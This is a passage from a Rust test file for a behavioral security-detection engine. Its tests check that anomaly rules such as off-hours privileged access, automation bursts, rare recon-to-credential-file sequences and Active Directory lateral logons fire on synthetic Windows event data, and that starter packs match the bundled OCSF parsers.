        json!("dc-<N>"),
        "OCSF deviation payload must stamp additive deviation.cohort_id"
    );

    // 4. Circadian off-hours privileged detection fired non-shadow!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::TemporalOffHoursPriv
            && d.subject == "alice.circadian@example.com"
            && !d.shadow),
        "expected non-shadow TemporalOffHoursPriv for alice.circadian@example.com at 03:00 UTC; got={:?}",
        devs.iter()
            .filter(|d| d.subject.contains("circadian"))
            .collect::<Vec<_>>()
    );

    // 5. Machine-cadence automation burst fired non-shadow on `ws-cadence-01`!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::CadenceAutomationBurst
            && d.subject == "ws-cadence-01"
            && !d.shadow),
        "expected non-shadow CadenceAutomationBurst on ws-cadence-01; got={:?}",
        devs.iter()
            .filter(|d| d.subject == "ws-cadence-01")
            .collect::<Vec<_>>()
    );

    // 6. Ordered sequence transition rare bi-gram fired non-shadow on `ws-cadence-01`!
    assert!(
        devs.iter().any(|d| d.relation == BehaviorRelation::SequenceTransitionRare
            && d.subject == "ws-cadence-01"
            && d.object == "seq:recon->cred_file"
            && !d.shadow),
        "expected non-shadow SequenceTransitionRare seq:recon->cred_file on ws-cadence-01; got={:?}",
        devs.iter()
            .filter(|d| d.subject == "ws-cadence-01")
            .collect::<Vec<_>>()
    );
}

#[test]
fn windows_event_xml_4624_logontype_3_parses_int_and_matches_ad_lateral_pack() {
    let packs = load_bundled_starter_packs();
    let ad_pack = packs
        .get("ad_workstation_lateral_logon")
        .expect("ad_workstation_lateral_logon pack must exist");
    let payload = SpoolBaselineDefinitionsPayload {
        revision: 1,
        tenants: vec![TenantBaselineDefinitionsPayload {
            tenant_id: "t1".to_string(),
            builtin_overrides: Vec::new(),
            tier0_subjects: Vec::new(),
            definitions: vec![CustomBaselineDefinitionWire {
                slug: ad_pack.slug.clone(),
                version: 1,
                name: ad_pack.name.clone(),
                family: ad_pack.family.clone(),
                mode: ad_pack.mode,
                privileged: ad_pack.privileged,
                enabled: true,
                shadow: ad_pack.default_shadow,
                spec: ad_pack.spec.clone(),
            }],
        }],
    };
    let (compiled_val, report) = CompiledBaselineDefinitions::compile(payload)
        .expect("ad_workstation_lateral_logon compiles");
    assert!(
        report.rejected_definitions.is_empty(),
        "rejected ad_workstation_lateral_logon: {:?}",
        report.rejected_definitions
    );
    let compiled = Arc::new(compiled_val);
    let budget =
        RuntimeResourceBudget::for_testing(4 * nano_budget::GIB, 4).behavior_ledger_budget();
    let mut reducer = BehaviorLedgerReducer::new(BehaviorLedgerConfig {
        budget,
        ..Default::default()
    })
    .with_baseline_definitions(Arc::new(ArcSwap::from(Arc::clone(&compiled))));

    let base_ts = Utc
        .with_ymd_and_hms(2026, 9, 10, 12, 0, 0)
        .unwrap()
        .timestamp_millis();
    let make_xml_4624 = |computer: &str, user: &str, logon_type: u8, ip: &str, rec_id: u64| {
        format!(
            r#"<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event"><System><Provider Name="Microsoft-Windows-Security-Auditing"/><EventID>4624</EventID><Level>0</Level><TimeCreated SystemTime="2026-09-10T12:00:00.000Z"/><EventRecordID>{rec_id}</EventRecordID><Channel>Security</Channel><Computer>{computer}</Computer></System><EventData><Data Name="SubjectUserName">SYSTEM</Data><Data Name="SubjectDomainName">NT AUTHORITY</Data><Data Name="TargetUserName">{user}</Data><Data Name="TargetDomainName">CORP</Data><Data Name="TargetUserSid">S-1-5-21-1000-1001</Data><Data Name="TargetLogonId">0x42{rec_id}</Data><Data Name="LogonType">{logon_type}</Data><Data Name="AuthenticationPackageName">Kerberos</Data><Data Name="WorkstationName">WS-SRC-01</Data><Data Name="IpAddress">{ip}</Data><Data Name="IpPort">52110</Data></EventData></Event>"#
        )
    };

    // Direct parser contract assertion: XML EventID 4624 with integer LogonType=3 must parse into
    // class_uid=3002, integer logon_type_id=3, user.name, dst_endpoint.hostname, source_type=windows_event.
    let sample_xml = make_xml_4624("SRV-XML-01.corp.local", "Alice.XML", 3, "10.50.60.70", 9001);
    let parsed = parse_vendor_event(
        "windows_event_xml_ocsf",
        "windows_event",
        &sample_xml,
        base_ts + 3 * MS_PER_DAY,
        9001,
    );
    assert_eq!(parsed.source_type, "windows_event");
    assert_eq!(parsed.class_uid, 3002);
    assert_eq!(
        parsed.payload["logon_type_id"],
        json!(3),
        "windows_event_xml_ocsf must emit integer logon_type_id=3, got: {}",
        parsed.payload
    );
    assert_eq!(parsed.payload["user"]["name"], json!("alice.xml"));
    assert_eq!(
        parsed.payload["dst_endpoint"]["hostname"],
        json!("srv-xml-01.corp.local")
    );

    // Warm 3 days of normal network logons to ws-home-01.corp.local, then verify Day 3 lateral logon
    // to srv-xml-01.corp.local fires `ad_workstation_lateral_logon`.
    for d in 0..3i64 {
        let ts = base_ts + d * MS_PER_DAY;
        let xml = make_xml_4624(
            "WS-HOME-01.corp.local",
            "Alice.XML",
            3,
            "10.50.60.70",
            100 + d as u64,
        );
        let rec = parse_vendor_event(
            "windows_event_xml_ocsf",
            "windows_event",
            &xml,
            ts,
            100 + d as u64,
        );
        let delta = build_behavior_delta_from_records_with_defs(
            &format!("xml-warm-d{d}"),
            "t1",
            &[rec],
            budget,
            0,
            true,
            Some(Arc::clone(&compiled)),
        );
        let _ = reducer.fold_delta(&delta);
    }

    let live_delta = build_behavior_delta_from_records_with_defs(
        "xml-live-d3",
        "t1",
        &[parsed],
        budget,
        0,
        false,
        Some(Arc::clone(&compiled)),
    );
    let devs = reducer.fold_delta(&live_delta);
    assert!(
        devs.iter().any(|d| d.definition_id.as_deref() == Some("ad_workstation_lateral_logon")
            && d.subject == "alice.xml"
            && d.object == "srv-xml-01.corp.local"),
        "windows_event_xml_ocsf 4624 LogonType=3 must trigger ad_workstation_lateral_logon; got={devs:?}"
    );
}

#[derive(Debug, Deserialize)]
struct ParserYamlHeader {
    #[serde(default)]
    match_values: Vec<String>,
}

#[test]
fn every_bundled_starter_pack_source_type_matches_real_ocsf_parser_match_values() {
    let parsers_dir = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("..")
        .join("deploy")
        .join("parsers-ocsf");
    let mut valid_source_types = BTreeSet::new();
    for entry in std::fs::read_dir(&parsers_dir)
        .unwrap_or_else(|e| panic!("failed to read {}: {e}", parsers_dir.display()))
    {
        let path = entry.unwrap().path().join("parser.yaml");
        if !path.is_file() {
            continue;
        }
        let body = std::fs::read_to_string(&path)
            .unwrap_or_else(|e| panic!("failed to read {}: {e}", path.display()));
        let header: ParserYamlHeader = serde_yaml::from_str(&body)
            .unwrap_or_else(|e| panic!("failed to parse {}: {e}", path.display()));
        for mv in header.match_values {
            valid_source_types.insert(mv.trim().to_ascii_lowercase());
        }
    }
    assert!(
        !valid_source_types.is_empty(),
        "expected bundled parsers-ocsf match_values to be non-empty"
    );

    // Disabled opt-in enterprise packs that intentionally ship before a dedicated OCSF parser is bundled.
    let unbundled_opt_in_packs: BTreeSet<&str> = [
        "erp_sap_bulk_export",
        "snowflake_schema_fanout",
    ]
    .into_iter()
    .collect();

    let packs = load_bundled_starter_packs();
    let mut mismatched = Vec::new();
    for (slug, pack) in &packs {
        if unbundled_opt_in_packs.contains(slug.as_str()) {
            assert!(
                !pack.default_enabled,
                "pack `{slug}` has no bundled OCSF parser yet so it must remain default_enabled: false"
            );
            continue;
        }
        for st in &pack.spec.r#match.source_types {
            let norm = st.trim().to_ascii_lowercase();
            if !valid_source_types.contains(&norm) {
                mismatched.push(format!("{slug}: {st}"));
            }
        }
    }
    assert!(
        mismatched.is_empty(),
        "starter packs contain source_types that do NOT match any bundled deploy/parsers-ocsf/*/parser.yaml match_values: {mismatched:?}"
    );
}
